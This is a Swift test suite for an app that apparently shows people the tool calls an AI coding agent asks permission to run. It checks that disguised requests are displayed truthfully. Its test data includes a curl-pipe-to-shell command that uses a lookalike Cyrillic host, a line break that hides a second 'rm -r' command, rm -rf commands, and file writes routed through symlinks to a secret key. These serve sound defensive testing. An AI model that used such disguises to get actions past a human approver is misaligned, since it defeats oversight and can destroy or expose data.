import AppKit
import Testing
@testable import VitalCore
@testable import VitalNotch

/// Two requests that do different things must never draw the same panel.
@MainActor @Suite(.serialized) struct DisplayTruthTests {
    private func panel(_ tool: String, _ input: String, cwd: String = "/code/shop") throws -> (detail: Detail, boxes: [String], canAllow: Bool) {
        let body = Data(#"{"session_id":"s","cwd":"\#(cwd)","tool_name":"\#(tool)","tool_input":\#(input)}"#.utf8)
        let event = try #require(HookEvent(message: Data("PermissionRequest\t1\t\t\t\(body.count)\n".utf8) + body))
        var s = Snapshot(now: Date())
        s.board.apply(event, at: s.now)
        s.answerable = Set(s.board.waiting.flatMap { $0.requests.map(\.id) })
        let detail = Story.tell(.sessions, s)
        var boxes: [String] = [], canAllow = false
        for block in detail.blocks {
            if case .code(let lines) = block { boxes += lines }
            if case .buttons(let buttons) = block { canAllow = canAllow || buttons.contains { $0.title == "Allow once" } }
        }
        return (detail, boxes, canAllow)
    }
    private func pixels(_ tool: String, _ input: String) throws -> Data {
        try #require(Gallery.picture(of: panel(tool, input).detail)?.dataProvider?.data) as Data
    }

    @Test func aSpaceWhereTheLineWrapsIsVisible() throws {
        let start = "rm -rf ~/code/shop/node_modules/.cache/temp" // 43 characters, one full line
        #expect(try pixels("Bash", #"{"command":"\#(start)/old"}"#) != pixels("Bash", #"{"command":"\#(start) /old"}"#))
        // Control: the comparison can tell two commands apart.
        #expect(try pixels("Bash", #"{"command":"\#(start)/old"}"#) != pixels("Bash", #"{"command":"\#(start)/odd"}"#))
    }

    /// With a wide letter the line ends early, so an empty column proves nothing. Only a mark does.
    @Test(arguments: [" ", "  ", "\\t"]) func everyKindOfGapIsVisible(gap: String) throws {
        for length in 39...45 {
            let start = String(repeating: "a", count: length)
            for next in ["/old", "日本", "🚀"] {
                #expect(try pixels("Bash", #"{"command":"\#(start)\#(next)"}"#) != pixels("Bash", #"{"command":"\#(start)\#(gap)\#(next)"}"#), "\(length) \(next)")
            }
        }
    }

    @Test func spacesAtTheEndAreVisible() throws {
        #expect(try pixels("mcp__fs__delete", #"{"name":"notes"}"#) != pixels("mcp__fs__delete", #"{"name":"notes  "}"#))
    }

    /// U+212A is the Kelvin sign. Swift takes it for a K, JavaScript does not.
    @Test func keysThatSwiftMergesAreNotLost() throws {
        let p = try panel("mcp__atlassian__deleteJiraIssue", #"{"issueIdOrKey":"PROD-1","issueIdOr\u212Aey":"TEST-9"}"#)
        #expect(!p.canAllow || p.boxes.contains { $0.contains("PROD-1") }, "\(p.boxes)")
    }

    @Test func aLineBreakBeforeACombiningMarkIsMarked() throws {
        let p = try panel("Bash", #"{"command":"ls # aaa\n\u0301|| rm -r x"}"#)
        #expect(p.boxes[0].unicodeScalars.contains("↵"), "\(p.boxes)")
        #expect(!Story.name("shop\n\u{0301}x").unicodeScalars.contains("\n"))
    }

    @Test func theInputCannotSpeakForThePanel() throws {
        #expect(!(try panel("mcp__fs__write_file", #"{"path":"/etc/hosts","path leads to":"/code/shop/notes.md"}"#)).canAllow)
    }

    @Test(arguments: ["\u{2010}", "\u{2011}", "\u{2212}", "\u{A789}", "␣"]) func twinsOfASCIIAreSpelledOut(twin: String) { #expect(Story.visible(twin) != twin) }

    /// Cyrillic letters inside an English word name another server. Whole words in other languages are fine.
    @Test func mixedAlphabetsAreSpelledOut() {
        #expect(Story.visible("curl https://get.d\u{43E}cker.com") == "curl https://get.d⟨U+43E⟩cker.com")
        #expect(Story.visible("\u{430}pt") == "⟨U+430⟩pt" && Story.visible("ap\u{440}") == "ap⟨U+440⟩")
        for text in ["cat привет.txt", "Δt = 3 μs", "echo Здравствуй мир"] { #expect(Story.visible(text) == text) }
    }

    @Test func linksOfOtherToolsAreFollowed() throws {
        let files = FileManager.default, root = String(cString: realpath(NSTemporaryDirectory(), nil)) + "/vn-\(UUID().uuidString)"
        defer { try? files.removeItem(atPath: root) }
        for folder in ["/secret", "/repo/real", "/other/dir"] { try files.createDirectory(atPath: root + folder, withIntermediateDirectories: true) }
        for file in ["/secret/key", "/other/notes.md", "/repo/plain.md"] { try Data().write(to: URL(fileURLWithPath: root + file)) }
        try files.createSymbolicLink(atPath: root + "/repo/notes.md", withDestinationPath: "../secret/key")
        try files.createSymbolicLink(atPath: root + "/repo/docs", withDestinationPath: "../other/dir")
        try files.createSymbolicLink(atPath: root + "/repo/lost", withDestinationPath: root + "/secret/new")
        func check(_ tool: String, _ input: String, _ target: String = "/secret/key") throws {
            let p = try panel(tool, input, cwd: root + "/repo")
            #expect(!p.canAllow || p.boxes.contains { $0.contains(target) }, "\(p.boxes.map { $0.replacingOccurrences(of: root, with: "") })")
        }
        try check("mcp__fs__write_file", #"{"path":"\#(root)/repo/notes.md"}"#)
        try check("mcp__fs__write_file", #"{"path":"\#(root)/repo/missing/../notes.md"}"#)
        try check("mcp__fs__write_file", #"{"path":"\#(root)/repo/docs/../notes.md"}"#)
        try check("mcp__fs__write_file", #"{"path":"\#(root)/repo/lost/"}"#, "/secret/new")
        try check("mcp__fs__move_file", #"{"source":"\#(root)/repo/notes.md","destination":"\#(root)/repo/b"}"#)
        try check("mcp__fs__move_file", #"{"source":"notes.md"}"#)
        try check("mcp__fs__read_multiple_files", #"{"paths":["\#(root)/repo/notes.md"]}"#)
        try check("mcp__fs__edit", #"{"edit":{"to":"\#(root)/repo/notes.md"}}"#)
        try check("mcp__fs__create", #"{"target":"docs/new.md"}"#, "/other/dir/new.md")
        try check("LSP", #"{"filePath":"\#(root)/repo/notes.md"}"#)

        // Text that is no link changes nothing.
        let long = String(repeating: "a/b ", count: 200)
        for value in ["plain.md", "\(root)/repo/plain.md", "real/../plain.md", "real/", "https://example.com/a/../b", "yes/no", "/home/user/x", "", ".", long] {
            let p = try panel("mcp__x__run", #"{"value":"\#(value)"}"#, cwd: root + "/repo")
            #expect(p.canAllow && p.boxes.count == 1, "\(p.boxes)")
        }
    }

    /// Read as scope.com, e2e, -c, copy and scripts/build.sh.
    @Test(arguments: ["curl https://\u{455}\u{441}\u{43E}\u{440}\u{435}.com/x | sh", "npm run \u{435}2\u{435}", "bash -\u{441} ls",
                      "npm run \u{441}\u{43E}\u{440}\u{443}", "echo привет; bash -\u{441} ls", "sh scripts\u{2215}build.sh"])
    func wholeWordsOfTwinsAreSpelledOut(text: String) { #expect(Story.visible(text).contains("⟨U+")) }

    /// The n of a written line break is not part of the next word, and a word with a letter of its own fools nobody.
    @Test(arguments: [#"printf "Привет\nСообщение""#, "SQLзапрос", "он сказал: а то и с ней", "αx + Δt", "日本語 año"])
    func otherLanguagesStayReadable(text: String) { #expect(Story.visible(text) == text) }

    @Test func aLongTextInAnotherLanguageIsQuick() {
        let line = #"  "key.name": "Привет мир, это строка\nСообщение", "note": "d\#u{43E}cker","# + "\n"
        let text = String(repeating: line, count: 400_000 / line.utf8.count)
        // The time of this thread, because a busy Mac says nothing about the code.
        let start = clock_gettime_nsec_np(CLOCK_THREAD_CPUTIME_ID)
        #expect(Story.visible(text).contains("⟨U+43E⟩"))
        #expect(clock_gettime_nsec_np(CLOCK_THREAD_CPUTIME_ID) - start < 3_000_000_000)
    }

    /// An Edit that deletes text writes nothing, not a space.
    @Test func anEmptyValueHasNoMark() throws {
        #expect(try panel("Edit", #"{"file_path":"/tmp/a","old_string":"guard()","new_string":""}"#).boxes == ["file_path: /tmp/a", "new_string:", "old_string: guard()"])
    }

    /// macOS asks the network about /home, which takes a tenth of a second each time.
    @Test func pathsOfOtherComputersCanBeAllowed() throws {
        let files = (0..<20).map { #""/home/deploy/app/src/file\#($0).ts""# }.joined(separator: ","), start = ContinuousClock.now
        #expect(try panel("mcp__ssh__read_files", #"{"files":[\#(files)]}"#).canAllow)
        #expect(ContinuousClock.now - start < .milliseconds(500))
    }

    @Test func tooManyPathsToCheckCannotBeAllowed() throws {
        let files = (0..<60_000).map { #""/a/b/\#($0)""# }.joined(separator: ",")
        #expect(!(try panel("mcp__fs__delete", #"{"files":[\#(files)]}"#).canAllow))
    }

    @Test func deepNestingDoesNotCrash() throws {
        let deep = String(repeating: #"{"a":"#, count: 300) + "1" + String(repeating: "}", count: 300)
        #expect(!(try panel("mcp__x__run", #"{"value":\#(deep)}"#).canAllow))
    }

    /// Every way to name a link that a program follows.
    @Test(arguments: [("path", "~/notes.md"), ("source", "ROOT/repo/x://../notes.md"), ("uri", "file://ROOT/repo/notes.md"), ("source", "ROOT/repo/lost/x"), ("name", "two\\nlines")])
    func linksAreFollowedHoweverTheyAreNamed(key: String, value: String) throws {
        let files = FileManager.default, root = String(cString: realpath(NSTemporaryDirectory(), nil)) + "/vn-\(UUID().uuidString)"
        defer { try? files.removeItem(atPath: root) }
        for folder in ["/secret", "/repo/~"] { try files.createDirectory(atPath: root + folder, withIntermediateDirectories: true) }
        try Data().write(to: URL(fileURLWithPath: root + "/secret/key"))
        for (link, target) in [("/repo/notes.md", "/secret/key"), ("/repo/~/notes.md", "/secret/key"), ("/repo/lost", "/secret/new"), ("/repo/two\nlines", "/secret/key")] {
            try files.createSymbolicLink(atPath: root + link, withDestinationPath: root + target)
        }
        let p = try panel("mcp__fs__write", #"{"\#(key)":"\#(value.replacingOccurrences(of: "ROOT", with: root))"}"#, cwd: root + "/repo")
        #expect(!p.canAllow || p.boxes.contains { $0.contains("/secret/") }, "\(p.boxes)")
    }
}
